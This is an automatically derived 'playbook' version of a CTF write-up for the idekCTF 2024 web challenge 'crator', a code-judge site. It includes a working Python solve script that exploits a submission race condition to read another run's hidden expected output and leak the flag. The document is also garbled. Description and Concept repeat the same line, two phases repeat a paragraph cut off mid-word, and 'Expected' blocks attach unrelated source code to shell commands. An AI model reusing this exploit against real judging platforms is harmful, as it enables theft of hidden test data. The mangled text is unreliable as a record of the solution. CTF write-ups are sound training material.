# crator

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4345B10CD28BC5B0`
> Repository: siunam321/CTF-Writeups
> Original path: idekCTF-2024/web/crator/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/idekCTF-2024/web/crator/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** IdekCTF 2024
**Difficulty:** 

## Description

Solved by: @siunam 63 solves / 257 points Author: @\_\_jw Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Concept

Solved by: @siunam 63 solves / 257 points Author: @\_\_jw Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Objective

Reproduce the documented solution for crator and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Exploitation

## Tools

burpsuite, python, file

## Phases

### enumeration: Enumeration

Index page: In here, we can see that there are 2 problems we can solve. Let's click on the problem "Hello, World!": In this problem, we'll need to print out the string "Hello, World!". Let's click on the "Submit" button: Oh, we need to be authenticated first. Let's create a new account and login then! Then head back to the first problem: Hmm... We can only use Python programming language: Anyway, let's try to print out the string "Hello, World!": Burp Suite HTTP history: Upon submission, it'll s

```bash
┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/crator)-[2024.08.19|20:48:53(HKT)]
└> file crator.tar.gz
crator.tar.gz: gzip compressed data, was "crator.tar", max compression, original size modulo 2^32 81920
┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/crator)-[2024.08.19|20:48:55(HKT)]
└> tar xvzf crator.tar.gz
attachments/
attachments/Dockerfile
attachments/app/
attachments/app/app.py
attachments/app/db.py
attachments/app/db.sqlite
attachments/app/sandbox.py
attachments/app/templates/
attachments/app/templates/index.html
attachments/app/templates/layout.html
attachments/app/templates/login.html
attachments/app/templates/problem.html
attachments/app/templates/register.html
attachments/app/templates/submission.html
attachments/app/templates/submissions.html
attachments/app/templates/submit.html
```

**Expected:** from sqlalchemy.orm import Session, DeclarativeBase, relationship, Mapped
import os
from sqlalchemy import create_engine, Column, Integer, String, ForeignKey, select
[...]
class ProblemTestCase(Base):
    __tablename__ = 'problem_test_cases'
    id: int = Column(Integer, primary_key=True)
    problem_id: str = Column(String, ForeignKey('problems.id'))
    input: str = Column(String)
    output: str = Column(String)
    hidden: bool = Column(Integer)
[...]
engine = create_engine('sqlite:///db.sqlite')
Base.metadata.create_all(engine)

with Session(engine) as db:
    flag = os.environ.get("FLAG")
    if flag:
        flag_case = db.scalar(select(ProblemTestCase).filter_by(problem_id="helloinput", hidden=True))
        # flag_case.input = flag
        flag_case.output = flag + "\n"
        db.commit()
...
app = Flask(__name__)
[...]
@app.route('/submit/', methods=['GET', 'POST'])
@login_required
def submit(problem_id):
    with Session(engine) as db:
        # Select problem
        problem = db.scalar(select(Problem).filter_by(id=problem_id))
        if not problem:
            abort(404)
        if request.method == 'GET':
            return render_template('submit.html'

### enumeration: Enumeration (command 2)

Index page: In here, we can see that there are 2 problems we can solve. Let's click on the problem "Hello, World!": In this problem, we'll need to print out the string "Hello, World!". Let's click on the "Submit" button: Oh, we need to be authenticated first. Let's create a new account and login then! Then head back to the first problem: Hmm... We can only use Python programming language: Anyway, let's try to print out the string "Hello, World!": Burp Suite HTTP history: Upon submission, it'll s

```bash
┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/crator)-[2024.08.19|21:11:14(HKT)]
└> sqlitebrowser attachments/app/db.sqlite
```

**Expected:** from sqlalchemy.orm import Session, DeclarativeBase, relationship, Mapped
import os
from sqlalchemy import create_engine, Column, Integer, String, ForeignKey, select
[...]
class ProblemTestCase(Base):
    __tablename__ = 'problem_test_cases'
    id: int = Column(Integer, primary_key=True)
    problem_id: str = Column(String, ForeignKey('problems.id'))
    input: str = Column(String)
    output: str = Column(String)
    hidden: bool = Column(Integer)
[...]
engine = create_engine('sqlite:///db.sqlite')
Base.metadata.create_all(engine)

with Session(engine) as db:
    flag = os.environ.get("FLAG")
    if flag:
        flag_case = db.scalar(select(ProblemTestCase).filter_by(problem_id="helloinput", hidden=True))
        # flag_case.input = flag
        flag_case.output = flag + "\n"
        db.commit()
...
app = Flask(__name__)
[...]
@app.route('/submit/', methods=['GET', 'POST'])
@login_required
def submit(problem_id):
    with Session(engine) as db:
        # Select problem
        problem = db.scalar(select(Problem).filter_by(id=problem_id))
        if not problem:
            abort(404)
        if request.method == 'GET':
            return render_template('submit.html'

### exploitation: Exploitation

Armed with the above information, we can write a solve script that contains the following steps: 1. Register a new account 2. Login to that new account 3. Submit 2 problem "Hello, Input!" code at the same time: 1. Submit a correct answer, which temporarily writes the last test case's output to /tmp/1.expected 2. Submit an incorrect answer, which reads the first request's last test case's output at /tmp/1.expected solve.py Flag: <REDACTED_FLAG>

```python
import asyncio
import aiohttp
from bs4 import BeautifulSoup

class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.REGISTER_ACCOUNT_URL = f'{self.baseUrl}/register'
        self.USERNAME, self.PASSWORD = 'user', 'password'
        self.LOGIN_URL = f'{self.baseUrl}/login'
        self.SUBMIT_HELLO_INPUT_PROBLEM_URL = f'{self.baseUrl}/submit/helloinput'
        
    async def registerAndLogin(self, session):
        await session.post(self.REGISTER_ACCOUNT_URL, data={ 'username': self.USERNAME, 'password': self.PASSWORD })
        await session.post(self.LOGIN_URL, data={ 'username': self.USERNAME, 'password': self.PASSWORD })
    
    async def sendSubmitRequest(self, session, payload, delay=False):
        # wait for the last test case's output is being written to /tmp/.expected
        if delay == True:
            await asyncio.sleep(0.2)

        async with session.post(self.SUBMIT_HELLO_INPUT_PROBLEM_URL, data={ 'code': payload }, allow_redirects=True) as response:
            responseText = await response.text()
            soup = BeautifulSoup(responseText, 'html.parser')
            result = soup.findAll('pre')[2].text.strip()
            if len(result) == 0:
                return 'No result'

            return result

    async def getAndExecuteSubmitRequestTask(self, session, submissionId):
        correctAnswer = '''\
answer = input()
print(answer)

# we want to print out the correct answer first, 
# then increase the race window
if answer != 'Welcome to Crator':
    while True:
        pass
'''
        payload = f'''\
with open('/tmp/{submissionId}.expected', 'r') as file:
    print(file.read())
'''

        tasks = list()
        tasks.append(self.sendSubmitRequest(session, correctAnswer))
        tasks.append(self.sendSubmitRequest(session, payload, delay=True))
        return await asyncio.gather(*tasks)

    async def solve(self, submissionId='1'):
        async with aiohttp.ClientSession() as session:
            await self.registerAndLogin(session)

            results = await self.getAndExecuteSubmitRequestTask(session, submissionId)
            for i, result in enumerate(results):
                if i == 0:
                    print(f'[+] First request output: {result}')
                elif i == 1:
                    print(f'[+] Second request output: {result}')

if __name__ == '__main__':
    baseUrl = 'https://crator-5ec1b9acda7c9be6.instancer.idek.team/'
    # baseUrl = 'http://localhost:1337'
    solver = Solver(baseUrl)

    # submissionId = '3'
    # asyncio.run(solver.solve(submissionId))
    asyncio.run(solver.solve())
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/crator)-[2024.08.20|9:35:47(HKT)]
└> python3 solve.py
[+] First request output: Welcome to Crator
[+] Second request output: <REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `idekCTF-2024/web/crator/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/idekCTF-2024/web/crator/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
